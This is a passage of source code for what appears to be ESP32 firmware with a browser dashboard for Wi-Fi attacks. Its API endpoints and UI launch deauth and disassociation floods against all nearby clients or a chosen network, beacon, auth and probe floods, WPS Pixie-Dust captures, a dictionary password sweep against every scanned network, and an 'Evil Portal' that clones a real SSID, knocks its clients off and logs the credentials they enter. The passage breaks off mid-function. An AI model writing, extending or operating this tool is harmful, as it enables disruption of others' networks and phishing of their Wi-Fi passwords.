async function pairSubmit(){
 const code=$('#pairInput').value.trim(),err=$('#pairErr'),btn=$('#pairGo');
 if(!/^\d{4}$/.test(code)){err.textContent='Enter the 4 digits shown on the device.';err.hidden=false;return;}
 btn.disabled=true;btn.classList.add('busy');
 const c=new AbortController(),tm=setTimeout(()=>c.abort(),6000);
 let answered=false,rejected=false;
 try{
  const r=await fetch('/api/pair?k='+encodeURIComponent(code),{cache:'no-store',signal:c.signal});
  answered=true;
  if(r.ok){K=code;sset('cydk',K);setPairChip();closePair(code);toast('Paired with device','ok');poll();return;}
  rejected=r.status===403||r.status===401;
 }catch(e){
 }finally{
  clearTimeout(tm);btn.disabled=false;btn.classList.remove('busy');
 }
 err.textContent=(answered||rejected)?'Code rejected or locked. After 8 wrong tries pairing locks for 30 s.':'Device did not answer - check Wi-Fi and try again.';
 err.hidden=false;$('#pairInput').focus();$('#pairInput').select();
}
function openPass(){
 if(passResolve)return passPromise;
 $('#passInput').value='';$('#passErr').hidden=true;$('#passGo').disabled=false;$('#passGo').classList.remove('busy');$('#passModal').hidden=false;setTimeout(()=>$('#passInput').focus(),60);
 passPromise=new Promise(r=>{passResolve=r;});
 return passPromise;
}
function closePass(v){$('#passModal').hidden=true;const r=passResolve;passResolve=null;passPromise=null;if(r)r(v||null);}
function passSubmit(){const v=$('#passInput').value.trim(),err=$('#passErr');if(!/^[\x21-\x7e]{8,10}$/.test(v)){err.textContent='Use 8-10 printable characters, no spaces.';err.hidden=false;return;}closePass(v);}
function ku(u){return u+(u.indexOf('?')>=0?'&':'?')+'k='+encodeURIComponent(K);}
async function j(u,opt){
 if(pairDismissed){const e=new Error('Pair code required');e.pair=1;throw e;}
 const c=new AbortController(),tm=setTimeout(()=>c.abort(),6000);
 let r;
 try{r=await fetch(ku(u),Object.assign({cache:'no-store',signal:c.signal},opt||{}));}finally{clearTimeout(tm);}
 if(r.status===403){
  if(pairDismissed){const e=new Error('Pair code required');e.pair=1;throw e;}
  const code=await openPair(K?'Pair code rejected - enter the current code shown on the device.':'Pair code required - enter the 4 digits shown on the CYD screen.');
  if(!code){const e=new Error('Pair code required');e.pair=1;throw e;}
  return j(u,opt);
 }
 if(!r.ok)throw new Error('HTTP '+r.status);
 const txt=await r.text();
 try{return JSON.parse(txt);}catch(e){throw new Error('Bad JSON from device');}
}
const TESTS=[
 [/^\/api\/deauth\?all=1/,'Start Deauth Flood?','Hops channels 1-13 and sends deauth and disassoc frames to every client it sees. This actively disrupts nearby Wi-Fi.','Start flood','danger'],
 [/^\/api\/deauth\?i=/,'Disassoc this network?','Sends deauth frames to clients of the selected AP on its channel.','Disassoc','danger'],
 [/^\/api\/beacon\?on=1/,'Start Beacon Spam?','Broadcasts bait SSIDs on the current channel. Clients are not disconnected.','Start beacons','warn'],
 [/^\/api\/auth/,'Start Auth Flood?','Sends authentication frames to churn AP client tables.','Start auth flood','primary'],
 [/^\/api\/(probeload|probeflood)/,'Start Probe Flood?','Broadcasts probe requests with bait SSIDs to churn nearby device tables.','Start probe flood','primary'],
 [/^\/api\/wps\?start=/,'Start WPS capture?','Runs a WPS enrollee handshake capture on the selected AP. The radio leaves this channel for up to 60 s.','Start capture','primary'],
 [/^\/api\/passtest\?run=1/,'Start Pass Test?','Tries a 12-key common list against every scanned network. Secured APs take up to 6.5 s per key; this can run for a while.','Start sweep','primary']
];
async function go(u,_ok,el){
 if(!_ok){for(const t of TESTS){if(t[0].test(u)){if(!await askConfirm(t[1],t[2],t[3],t[4]))return false;break;}}}
 if(el){el.disabled=true;el.classList.add('busy');}
 let ok=true;
 try{
  const a=await j(u);
  if(a&&a.ok===false){ok=false;toast(a.err||'Action rejected','err');}
  else if(u.indexOf('/api/bright')!==0){toast('Done','ok');}
 }catch(e){
  ok=false;
  if(e&&e.pair)toast('Pair code needed','err');
  else if(u.indexOf('/api/portal?on=1')===0)toast('Portal may be starting - rejoin the cloned SSID and reopen 192.168.4.1:8080','err');
  else toast((e&&e.message)||'Request failed','err');
 }finally{
  if(el){el.disabled=false;el.classList.remove('busy');}
  poll();
  if(u.indexOf('/api/wps')===0)setTimeout(async()=>{try{const w=await j('/api/wps?list=1');wpsList(w);}catch(e){}},300);
 }
 return ok;
}
async function scan(el){
 const box=$('#nets');
 box.innerHTML='<div class="loading"><span class="spin"></span> scanning...</div>';
 sel=-1;lastScan=[];$('#psid').textContent='none';
 if(el){el.disabled=true;el.classList.add('busy');}
 try{
  const st=await j('/api/scan?start=1');
  if(st&&st.ok===false){
   const em=st.err||'Scan rejected';
   box.innerHTML='<div class="empty err">'+esc(em)+'</div>';
   toast(em,'err');
   return;
  }
  let a=[];
  for(let i=0;i<10;i++){await new Promise(r=>setTimeout(r,800));a=await j('/api/scan');if(a&&a.length)break;}
  lastScan=Array.isArray(a)?a:[];
  renderNets();
  try{const w=await j('/api/wps?list=1');wpsList(w);}catch(e){}
 }catch(e){
  box.innerHTML='<div class="empty err">'+(e&&e.pair?'Pair code needed to scan.':esc((e&&e.message)||'Scan failed'))+'</div>';
  if(!(e&&e.pair))toast('Scan failed','err');
 }finally{if(el){el.disabled=false;el.classList.remove('busy');}}
}
function renderNets(){
 const a=lastScan;
 $('#nets').innerHTML=a.length?a.map((n,i)=>`<div class="item${i===sel?' sel':''}"><div class="grow"><div class="title">${esc(n.s)}</div><div class="meta"><span class="badge">ch ${n.c}</span><span class="badge">${n.r} dBm</span><span class="badge${n.o?' open':''}">${n.o?'OPEN':'WPA'}</span></div></div><div class="acts"><button class="btn primary sm" type="button" onclick="pick(${i})">SEL</button><button class="btn warn sm" type="button" onclick="go('/api/deauth?i=${i}',0,this)">DISASSOC</button></div></div>`).join(''):'<div class="empty">No networks yet. Tap SCAN WI-FI to look around.</div>';
}
function pick(i){
 sel=i;
 document.querySelectorAll('#nets .item').forEach((x,k)=>x.classList.toggle('sel',k===i));
 if(lastScan[i])$('#psid').textContent=lastScan[i].s;
}
async function portalStart(el){
 if(sel<0){toast('Tap SEL on a network first','err');return;}
 const s=$('#twin'),n=lastScan[sel],style=s.options[s.selectedIndex]?s.options[s.selectedIndex].text:'';
 const ok=await askConfirm('Start Evil Portal?','Clones "'+((n&&n.s)||('#'+sel))+'" ('+style.toLowerCase()+'), serves a login page on port 80 and disassocs its clients. The control AP moves to the clone: rejoin the cloned SSID and reopen 192.168.4.1:8080.','Start portal','danger');
 if(!ok)return;
 await go(`/api/portal?on=1&i=${sel}&t=${s.value}`,1,el);
}
function bars(n){
 n=n||[];
 let mx=1;for(let i=0;i<13;i++){const v=+n[i]||0;if(v>mx)mx=v;}
 let h='';
 for(let i=0;i<13;i++){const v=+n[i]||0;const pct=Math.max(3,Math.round(v/mx*100));h+=`<div class="bar" title="ch ${i+1}: ${v}"><div class="track"><i class="${v>0?'hot':''}" style="height:${pct}%"></i></div><span>${i+1}</span></div>`;}
 if(h!==barsCache){barsCache=h;$('#bars').innerHTML=h;}
}
async function poll(){
 if(inPoll||pairResolve)return;inPoll=true;
 try{
  const s=await j('/api/status');
  online=true;setLink(true);
  $('#mode').textContent=s.mode||'idle';
  $('#msg').textContent=s.msg||'idle';
  $('#liveDot').className='dot'+((s.mode&&s.mode!=='idle')?' active':'');
  $('#frames').textContent=s.sent||0;
  $('#ch').textContent=s.ch||'-';
  $('#probes').textContent=s.probes||0;
  $('#dfr').textContent=s.deauth||0;
  $('#dsc').textContent=s.disassoc||0;
  $('#hits').textContent=s.hits||0;
  bars(s.chan);
  $('#psid').textContent=s.portal||((sel>=0&&lastScan[sel])?lastScan[sel].s:'none');
  const dev=s.dev||[];
  $('#devs').innerHTML=dev.length?dev.map(d=>`<div class="row"><span class="mono">${esc(d.ip)}</span><span class="badge">${esc(d.os)}</span></div>`).join(''):'<div class="empty">no visitors yet</div>';
  const pt=s.pt||'idle',ptEl=$('#pt');ptEl.textContent=pt;ptEl.className='v'+(pt.indexOf('running')===0?' hot':'');
  $('#ptlog').textContent=s.ptlog||'';
  const ws=s.wps||'off',wEl=$('#wpsst');wEl.textContent=ws;wEl.className='v'+((ws.indexOf('capturing')===0||ws.indexOf('scanning')===0)?' hot':'');
  $('#wpslog').textContent=s.wpslog||'';
  if(ws!==wpsPrev){if(ws.indexOf('done')===0||ws==='off'){j('/api/wps?list=1').then(wpsList).catch(()=>{});}wpsPrev=ws;}
  $('#pw').textContent=(s.pwlen||0)+' chars';
  $('#fxst').textContent=['off','globe','radar','colour wash'][s.fx||0]||'off';
  $('#ver').textContent='v'+(s.ver||'?');
  const up=+s.up||0,uh=Math.floor(up/3600),um=Math.floor((up%3600)/60),us2=up%60;
  $('#hup').textContent=(uh?uh+'h ':'')+um+'m '+us2+'s';
  $('#hver').textContent='v'+(s.ver||'?');
  $('#hmode').textContent=s.mode||'idle';
 }catch(e){
  online=false;
  if(e&&e.pair)setLink(false,'pair');else setLink(false,'offline');
 }finally{inPoll=false;}
}
async function savedLogins(el){
 if(el){el.disabled=true;el.classList.add('busy');}
 try{
  const c=await j('/api/savedLogins');
  const box=$('#savedLogins');
  box.innerHTML=(Array.isArray(c)&&c.length)?c.map(x=>{
   const s=String(x),k=s.indexOf(' | ');
   const ss=k>=0?s.slice(0,k):s,pw=k>=0?s.slice(k+3):'';
   return `<div class="item"><div class="grow"><div class="title">${esc(ss)}</div>${k>=0?`<div class="pw mono">${esc(pw)}</div>`:''}</div><button class="btn ghost sm" type="button" data-v="${esc(s)}" onclick="copyText(this)">COPY</button></div>`;
  }).join(''):'<div class="empty">No saved captures yet.</div>';
 }catch(e){
  if(e&&e.pair){$('#savedLogins').innerHTML='<div class="empty err">Pair code required</div>';toast('Pair code required','err');}
  else toast('Could not load log','err');
 }
 finally{if(el){el.disabled=false;el.classList.remove('busy');}}
}
function fallbackCopy(v){try{const t=document.createElement('textarea');t.value=v;t.readOnly=true;t.style.position='fixed';t.style.top='0';t.style.left='-9999px';t.style.opacity='0';document.body.appendChild(t);t.focus();t.select();t.setSelectionRange(0,99999);const ok=document.execCommand('copy');t.remove();return ok;}catch(e){return false;}}
function copyText(el){const v=el.getAttribute('data-v')||'';const done=()=>toast('Copied','ok');if(navigator.clipboard&&navigator.clipboard.writeText){navigator.clipboard.writeText(v).then(done,()=>{fallbackCopy(v)?done():toast('Copy failed','err');});}else{fallbackCopy(v)?done():toast('Copy failed','err');}}
async function clearCreds(){
 if(!await askConfirm('Clear saved credentials?','Deletes every saved capture from NVS Saved Creds and clears the device screen rail. Also removes /cyd-log.txt from the SD card if a card is mounted.','Clear log','danger'))return;
 const ok=await go('/api/savedLogins?clear=1',1);
 if(ok)$('#savedLogins').innerHTML='<div class="empty">cleared</div>';
}
function wpsList(a){
 const list=Array.isArray(a)?a:[];
 $('#wps').innerHTML=list.length?list.map(w=>`<div class="item"><div class="grow"><div class="title">${esc(w.s)}</div><div class="meta"><span class="badge">ch ${w.c}</span><span class="badge">${w.r} dBm</span><span class="badge">flags ${w.f}</span></div></div><div class="acts"><button class="btn warn sm" type="button" onclick="go('/api/wps?start=${w.i}',0,this)">PIXIE</button></div></div>`).join(''):'<div class="empty">No WPS networks found yet. Tap SCAN WPS.</div>';
}
async function postPass(p){
 const c=new AbortController(),tm=setTimeout(()=>c.abort(),6000);
 try{return await fetch(ku('/api/pass'),{method:'POST',headers:{'Content-Type':'text/plain'},body:p,cache:'no-store',signal:c.signal});}
 finally{clearTimeout(tm);}
}
async function setPass(el){
 const p=await openPass();if(p===null)return;
 if(el){el.disabled=true;el.classList.add('busy');}
 try{
  let r=await postPass(p);
  if(r.status===403){if(await openPair('Pair code required to change the hotspot password.'))r=await postPass(p);}
  if(r.status===403){toast('Pair code required','err');return;}
  const a=await r.json();
  if(a&&a.ok)toast('Password saved - reboot to apply','ok');else toast((a&&a.err)||'Password rejected','err');
  poll();
 }catch(e){toast('Password change failed','err');}
 finally{if(el){el.disabled=false;el.classList.remove('busy');}}
}
async function reboot(){
 if(!await askConfirm('Restart the ESP?','The hotspot and dashboard drop for a few seconds. Any running radio test stops. A new hotspot password applies after reboot.','Reboot','danger'))return;
 try{
  const a=await j('/api/reboot');
  if(!a||!a.ok)throw new Error((a&&a.err)||'Rejected');
 }catch(e){
  if(e&&e.pair)toast('Pair code needed','err');
  else toast('Reboot failed'+((e&&e.message)?' - '+e.message:''),'err');
  return;
 }
 online=false;setLink(false,'offline');toast('Rebooting - rejoin the hotspot in a few seconds; new password applies after reboot','ok');
}
async function sdList(el){
 if(el){el.disabled=true;el.classList.add('busy');}
 try{
  const a=await j('/api/sd');
  if(!a||!a.ok){$('#sdf').innerHTML='<div class="empty err">no card mounted</div>';toast('No SD card mounted','err');return;}
  const files=Array.isArray(a.files)?a.files:[];
  $('#sdf').innerHTML=`<div class="row"><span class="k">CARD</span><span class="v">${(a.free/1048576).toFixed(1)} MB free of ${(a.total/1048576).toFixed(1)} MB</span></div>`+(files.length?files.map(f=>`<div class="row"><div class="mono" style="overflow-wrap:anywhere">${esc(f.n)}</div><span class="badge">${f.d?'dir':(f.s>1024?Math.round(f.s/1024)+' KB':f.s+' B')}</span></div>`).join('')+(a.more?'<div class="empty">first 100 shown - more on card</div>':''):'<div class="empty">empty</div>');
 }catch(e){
  if(e&&e.pair){$('#sdf').innerHTML='<div class="empty err">Pair code required</div>';toast('Pair code required','err');}
  else {$('#sdf').innerHTML='<div class="empty err">SD read failed</div>';toast('SD read failed','err');}
 }
 finally{if(el){el.disabled=false;el.classList.remove('busy');}}
}
async function saveLogs(el){
 if(el){el.disabled=true;el.classList.add('busy');}
 try{
  const a=await j('/api/save');
  if(a&&a.ok){
   $('#sdf').innerHTML='<div class="row okrow"><span class="k">SAVED</span><span class="v">/cyd-log.txt (session marker)</span></div>';
   toast('Session marker written to SD','ok');
  }else{
   const err=(a&&a.err)||'save failed';
   $('#sdf').innerHTML='<div class="row errrow"><span class="k">NOT SAVED</span><span class="v">'+esc(err)+'</span></div>';
   toast(err==='no card'?'No SD card mounted':'Save failed: '+err,'err');
  }
 }catch(e){
  if(e&&e.pair){$('#sdf').innerHTML='<div class="row errrow"><span class="k">NOT SAVED</span><span class="v">Pair code required</span></div>';toast('Pair code required','err');}
  else {$('#sdf').innerHTML='<div class="row errrow"><span class="k">NOT SAVED</span><span class="v">request failed</span></div>';toast('Save failed','err');}
 }
 finally{if(el){el.disabled=false;el.classList.remove('busy');}}
}
const cv=$('#snk'),cg=cv.getContext('2d');let snk=null,sdir=0,sfood=[10,6],stimer=null,sscore=0;
function snakeDraw(){
 cg.fillStyle='#070b10';cg.fillRect(0,0,300,180);
 cg.strokeStyle='rgba(90,140,110,.12)';cg.lineWidth=1;
 for(let x=15;x<300;x+=15){cg.beginPath();cg.moveTo(x+.5,0);cg.lineTo(x+.5,180);cg.stroke();}
 for(let y=15;y<180;y+=15){cg.beginPath();cg.moveTo(0,y+.5);cg.lineTo(300,y+.5);cg.stroke();}
 if(!snk){cg.fillStyle='#8d9aab';cg.font='600 13px ui-monospace,monospace';cg.textAlign='center';cg.fillText('TAP START',150,94);cg.textAlign='left';return;}
 snk.forEach((p,i)=>{cg.fillStyle=i?'#1f9d5a':'#35e07f';cg.fillRect(p[0]*15+1,p[1]*15+1,13,13);});
 cg.fillStyle='#ffb74a';cg.beginPath();cg.arc(sfood[0]*15+7.5,sfood[1]*15+7.5,5.5,0,6.2832);cg.fill();
}
function dir(d){if(!snk)return;if(d===0&&sdir===1)return;if(d===1&&sdir===0)return;if(d===2&&sdir===3)return;if(d===3&&sdir===2)return;sdir=d;}
function freeFood(){let x,y,ok=false;for(let k=0;k<200&&!ok;k++){x=Math.floor(Math.random()*20);y=Math.floor(Math.random()*12);ok=!snk.some(p=>p[0]===x&&p[1]===y);}sfood=[x,y];}
function snakeStart(){
 clearInterval(stimer);snk=[[6,6],[5,6],[4,6]];sdir=0;sscore=0;$('#snks').textContent=0;freeFood();snakeDraw();
 stimer=setInterval(()=>{
  if(!snk)return;
  const d=[[1,0],[-1,0],[0,1],[0,-1]][sdir];
  const h=[snk[0][0]+d[0],snk[0][1]+d[1]];
  const willEat=h[0]===sfood[0]&&h[1]===sfood[1];
  const body=willEat?snk:snk.slice(0,-1);
  if(h[0]<0||h[0]>19||h[1]<0||h[1]>11||body.some(p=>p[0]===h[0]&&p[1]===h[1])){
   clearInterval(stimer);stimer=null;snk=null;
   cg.fillStyle='#070b10';cg.fillRect(0,0,300,180);
   cg.fillStyle='#ff5d6c';cg.font='700 15px ui-monospace,monospace';cg.textAlign='center';cg.fillText('GAME OVER - '+sscore,150,96);cg.textAlign='left';
   return;
  }
  snk.unshift(h);
  if(willEat){sscore+=10;$('#snks').textContent=sscore;freeFood();}else snk.pop();
  snakeDraw();
 },110);
}
snakeDraw();
let stx=0,sty=0;
cv.addEventListener('touchstart',e=>{stx=e.touches[0].clientX;sty=e.touches[0].clientY;},{passive:true});
cv.addEventListener('touchend',e=>{const dx=e.changedTouches[0].clientX-stx,dy=e.changedTouches[0].clientY-sty;if(Math.max(Math.abs(dx),Math.abs(dy))<18)return;if(Math.abs(dx)>Math.abs(dy))dir(dx>0?0:1);else dir(dy>0?2:3);},{passive:true});
document.addEventListener('keydown',e=>{
 if(pairResolve||cfRes||passResolve){if(e.key==='Escape'){if(pairResolve)closePair(null);else if(passResolve)closePass(null);else closeConfirm(false);}return;}
 if(!cv.offsetParent)return;
 const k={ArrowRight:0,ArrowLeft:1,ArrowDown:2,ArrowUp:3}[e.key];
 if(k!==undefined){e.preventDefault();dir(k);}
});
document.querySelectorAll('.modal').forEach(m=>m.addEventListener('click',e=>{if(e.target!==m)return;if(m.id==='confirmModal')closeConfirm(false);else if(m.id==='pairModal')closePair(null);else if(m.id==='passModal')closePass(null);}));
setPairChip();
if(!K){setLink(false,'pair');openPair('Enter the 4-digit pair code shown on the device WEB CTRL screen.');}
poll();
setInterval(poll,1200);
(async()=>{try{const a=await j('/api/wps?list=1');wpsList(a);}catch(e){}})();
</script></body></html>
)HTML";

// --------------------------------------------------------------------------
// dashboard endpoints
// --------------------------------------------------------------------------
// The AP being up is not authorisation: anyone in radio range can reach the
// dashboard, so control and private data need the code shown on the panel.
bool pairOk() {
  static uint8_t fails = 0;
  static uint32_t lockedUntil = 0;
  if (gPairCode.length() == 0) return false;
  if (millis() < lockedUntil) return false;
  String k = server.arg("k");
  if (k.length() == 0) k = server.header("X-Pair");
  if (k.length() && k == gPairCode) {
    fails = 0;
    return true;
  }
  if (k.length()) {
    // Slow down guessing: a 4-digit code is only 9000 values.
    if (++fails >= 8) {
      fails = 0;
      lockedUntil = millis() + 30000;
    }
  }
  return false;
}

void beginApi() {
  // WebServer::on() appends handlers and stop() never clears them; a second
  // beginApi() would double-register every route.
  static bool apiBegun = false;
  if (apiBegun) return;
  apiBegun = true;
  static const char *pk[] = {"X-Pair"};
  server.collectHeaders(pk, 1);
  server.on("/", HTTP_GET, []() {
    server.sendHeader("Cache-Control", "no-store");
    server.send_P(200, "text/html", DASH);
  });

  server.on("/api/pair", HTTP_GET, []() {
    bool ok = pairOk();
    server.send(ok ? 200 : 403, "application/json",
                ok ? "{\"ok\":true}" : "{\"ok\":false}");
  });

  server.on("/api/status", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    String j = "{";
    const char *mode = gPortalOn ? "portal"
                       : gMode == M_DEAUTH_ALL ? "deauth-all"
                       : gMode == M_DEAUTH_AP ? "deauth-ap"
                       : gMode == M_BEACON ? "beacon"
                       : gMode == M_AUTH ? "auth-load"
                       : gMode == M_PROBE_LOAD ? "probe-load"
                       : gMode == M_RECON_PROBE ? "probe-sniff"
                       : gMode == M_RECON_CHAN ? "channel-map"
                       : gMode == M_RECON_IDS ? "deauth-ids" : "idle";
    j += "\"mode\":\"" + String(mode) + "\",";
    j += "\"msg\":\"" + jsonEscape(gMsg) + "\",";
    j += "\"sent\":" + String(gSent) + ",";
    j += "\"ch\":" + String(gHop) + ",";
    j += "\"probes\":" + String(gProbes) + ",";
    j += "\"deauth\":" + String(gDeauthFrames) + ",";
    j += "\"disassoc\":" + String(gDisassocFrames) + ",";
    j += "\"chan\":[";
    for (int i = 1; i <= 13; i++) {
      if (i > 1) j += ",";
      j += String(gChFrames[i]);
    }
    j += "],";
    j += "\"portal\":\"" + jsonEscape(gPortalSsid) + "\",";
    j += "\"hits\":" + String(gPortalHits) + ",";
    j += "\"dev\":[";
    static const char *osName[] = {"?", "android", "ios", "windows", "mac",
                                   "linux"};
    for (int i = 0; i < gVisitorCount; i++) {
      if (i) j += ",";
      char ip[20];
      snprintf(ip, sizeof(ip), "%u.%u.%u.%u",
               (unsigned)(gVisitors[i].ip >> 24) & 0xFF,
               (unsigned)(gVisitors[i].ip >> 16) & 0xFF,
               (unsigned)(gVisitors[i].ip >> 8) & 0xFF,
               (unsigned)gVisitors[i].ip & 0xFF);
      j += "{\"ip\":\"" + String(ip) + "\",\"os\":\"" +
           String(osName[gVisitors[i].os < 6 ? gVisitors[i].os : 0]) + "\"}";
    }
    j += "],";
    j += "\"pt\":\"" + String(gPt == PT_RUN ? "running" : gPt == PT_DONE ? "done" : "idle") +
         " " + String(gPtTried) + "/" + String(gPtOk) + "\",";
    j += "\"ptlog\":\"" + jsonEscape(gPtLog) + "\",";
    j += "\"wps\":\"" + String(gWpsState == WPS_SCAN ? "scanning" : gWpsState == WPS_RUN ? "capturing" : gWpsState == WPS_DONE ? "done " + String(wpsCount()) : "off") + "\",";
    j += "\"wpslog\":\"" + jsonEscape(String("M:") + String(gWpsMsg, BIN) + "\n" + "PKE:" + String(gPkeHex).substring(0, 64) + "\nPKR:" + String(gPkrHex).substring(0, 64) + "\nEN:" + String(gEnHex) + "\nRN:" + String(gRnHex)) + "\",";
    j += "\"pwlen\":" + String(readWebPass().length());
    j += ",\"ver\":\"" CYDRA_VERSION "\"";
    j += ",\"fx\":" + String(gFx);
    j += ",\"up\":" + String((uint32_t)(millis() / 1000));
    j += "}";
    server.send(200, "application/json", j);
  });

  server.on("/api/scan", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    if (server.hasArg("start") && gPortalOn) {
      server.send(200, "application/json", "{\"ok\":false,\"err\":\"portal running\"}");
      return;
    }
    if (server.hasArg("start")) {
      if (gMode != M_IDLE || gPt != PT_OFF || gWpsState == WPS_SCAN ||
          gWpsState == WPS_RUN)
        stopAll();
      gScanCount = 0;
      gScanPending = false;
      WiFi.scanDelete();
      int sr = WiFi.scanNetworks(true, true);
      gScanPending = (sr != WIFI_SCAN_FAILED);
      if (sr == WIFI_SCAN_FAILED) {
        server.send(200, "application/json", "{\"ok\":false,\"err\":\"scan failed to start\"}");
        return;
      }
    }
    String j = "[";
    for (int i = 0; i < gScanCount; i++) {
      if (i) j += ",";
      j += "{\"s\":\"" + jsonEscape(String(gScan[i].ssid)) + "\",";
      j += "\"c\":" + String(gScan[i].ch) + ",";
      j += "\"r\":" + String(gScan[i].rssi) + ",";
      j += "\"o\":" + String(gScan[i].open ? "true" : "false") + "}";
    }
    j += "]";
    server.send(200, "application/json", j);
  });

  server.on("/api/deauth", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    if (gPortalOn) {
      server.send(200, "application/json", "{\"ok\":false,\"err\":\"portal running\"}");
      return;
    }
    if (server.hasArg("all")) {
      if (server.arg("all") != "1") {
        server.send(200, "application/json",
                    "{\"ok\":false,\"err\":\"use all=1 or i=N\"}");
        return;
      }
      stopAll();
      gMode = M_DEAUTH_ALL;
      gTargetSsid[0] = 0;
      wifi_tests::sniffStart(nullptr, 6);
      gHop = 1;
      gMsg = "deauth all, hopping 1-13";
      gStarted = millis();
    } else if (server.hasArg("i")) {
      int i = -1;
      if (!parseUIntArg(server.arg("i"), i) || i < 0 || i >= gScanCount) {
        server.send(200, "application/json",
                    "{\"ok\":false,\"err\":\"scan and pick a network first\"}");
        return;
      }
      stopAll();
      memcpy(gTarget, gScan[i].bssid, 6);
      gTargetCh = gScan[i].ch;
      snprintf(gTargetSsid, sizeof(gTargetSsid), "%s", gScan[i].ssid);
      wifi_tests::sniffStart(gTarget, gTargetCh);
      esp_wifi_set_channel(gTargetCh, WIFI_SECOND_CHAN_NONE);
      gHop = gTargetCh;
      gHopAt = millis();
      gMode = M_DEAUTH_AP;
      gStarted = millis();
      gMsg = String("deauth ") + gTargetSsid;
    } else {
      server.send(200, "application/json",
                  "{\"ok\":false,\"err\":\"use all=1 or i=N\"}");
      return;
    }
    server.send(200, "application/json", "{\"ok\":true}");
  });

  server.on("/api/beacon", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    if (!server.hasArg("on") || (server.arg("on") != "0" && server.arg("on") != "1")) {
      server.send(200, "application/json",
                  "{\"ok\":false,\"err\":\"use on=1 or on=0\"}");
      return;
    }
    bool on = server.arg("on") == "1";
    if (on) {
      if (gPortalOn) {
        server.send(200, "application/json", "{\"ok\":false,\"err\":\"portal running\"}");
        return;
      }
      stopAll();
      if (gApOn) WiFi.mode(WIFI_AP_STA);
      gMode = M_BEACON;
      gMsg = "beacon test";
    } else {
      if (gMode == M_BEACON && gApOn) WiFi.mode(WIFI_AP);
      stopAll();
      gMsg = "stopped";
    }
    server.send(200, "application/json", "{\"ok\":true}");
  });

  server.on("/api/auth", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    if (gPortalOn) {
      server.send(200, "application/json", "{\"ok\":false,\"err\":\"portal running\"}");
      return;
    }
    stopAll();
    WiFi.mode(WIFI_AP);
    gMode = M_AUTH;
    gMsg = "auth load";
    server.send(200, "application/json", "{\"ok\":true}");
  });

  server.on("/api/probeload", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    if (gPortalOn) {
      server.send(200, "application/json", "{\"ok\":false,\"err\":\"portal running\"}");
      return;
    }
    stopAll();
    WiFi.mode(WIFI_AP);
    gMode = M_PROBE_LOAD;
    gMsg = "probe load";
    server.send(200, "application/json", "{\"ok\":true}");
  });

  server.on("/api/recon", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    if (gPortalOn) {
      server.send(200, "application/json", "{\"ok\":false,\"err\":\"portal running\"}");
      return;
    }
    String m = server.arg("m");
    if (m == "probe") reconStart(M_RECON_PROBE);
    else if (m == "chan") reconStart(M_RECON_CHAN);
    else if (m == "ids") reconStart(M_RECON_IDS);
    else {
      server.send(200, "application/json",
                  "{\"ok\":false,\"err\":\"use m=probe|chan|ids\"}");
      return;
    }
    server.send(200, "application/json", "{\"ok\":true}");
  });

  server.on("/api/stop", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    if (gPortalOn) {
      // Flush the reply before the control loop tears the clone AP down.
      gPortalReq = false;
      gPortalStopReq = true;
    } else {
      stopAll();
    }
    gMsg = "stopped";
    server.send(200, "application/json", "{\"ok\":true}");
  });

  server.on("/api/portal", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    if (!server.hasArg("on") || (server.arg("on") != "0" && server.arg("on") != "1")) {
      server.send(200, "application/json",
                  "{\"ok\":false,\"err\":\"use on=1 or on=0\"}");
      return;
    }
    bool on = server.arg("on") == "1";
    bool ok = true;
    if (on) {
      int i = -1, twin = 0;
      if (!parseUIntArg(server.arg("i"), i) || i < 0 || i >= gScanCount) {
        server.send(200, "application/json",
                    "{\"ok\":false,\"err\":\"scan and pick a network first\"}");
        return;
      }
      if (String(gScan[i].ssid) == "(hidden)") {
        server.send(200, "application/json",
                    "{\"ok\":false,\"err\":\"hidden SSID can't be cloned\"}");
        return;
      }
      if (server.hasArg("t") && !parseUIntArg(server.arg("t"), twin)) {
        server.send(200, "application/json",
                    "{\"ok\":false,\"err\":\"invalid twin\"}");
        return;
      }
      // Reply over the current AP first; the control loop flushes the answer
      // and then starts the clone so the dashboard is not cut off mid-request.
      gPortalStopReq = false;
      gPortalReqIdx = i;
      gPortalReqTwin = (twin < 0 || twin > 3) ? 0 : twin;
      gPortalReq = true;
    } else {
      gPortalReq = false;
      // Flush the reply before the control loop tears the clone AP down.
      gPortalStopReq = true;
    }
    server.send(200, "application/json",
                ok ? "{\"ok\":true}"
                   : "{\"ok\":false,\"err\":\"" + jsonEscape(gMsg) + "\"}");
  });

  server.on("/api/passtest", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    if (gPortalOn) {
      server.send(200, "application/json", "{\"ok\":false,\"err\":\"portal running\"}");
      return;
    }
    if (server.arg("clear") == "1") {
      ptReset();
      gPtFail = "";
      Preferences failPrefs;
      if (failPrefs.begin("cydpasstest", false)) {
        failPrefs.remove("fail");
        failPrefs.end();
      }
    } else {
      ptStart();
    }
    server.send(200, "application/json", "{\"ok\":true}");
  });

  server.on("/api/wps", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    if (server.hasArg("scan")) {
      if (gPortalOn) {
        server.send(200, "application/json", "{\"ok\":false,\"err\":\"portal running\"}");
        return;
      }
      wpsScanBegin();
      server.send(200, "application/json", "{\"ok\":true}");
    } else if (server.hasArg("start")) {
      if (gPortalOn) {
        server.send(200, "application/json", "{\"ok\":false,\"err\":\"portal running\"}");
        return;
      }
      int idx = -1;
      if (!parseUIntArg(server.arg("start"), idx) || idx < 0 || idx >= wpsCount()) {
        server.send(200, "application/json",
                    "{\"ok\":false,\"err\":\"no such wps network\"}");
      } else if (!wpsPixieStart(idx)) {
        server.send(200, "application/json",
                    "{\"ok\":false,\"err\":\"wps start failed\"}");
      } else {
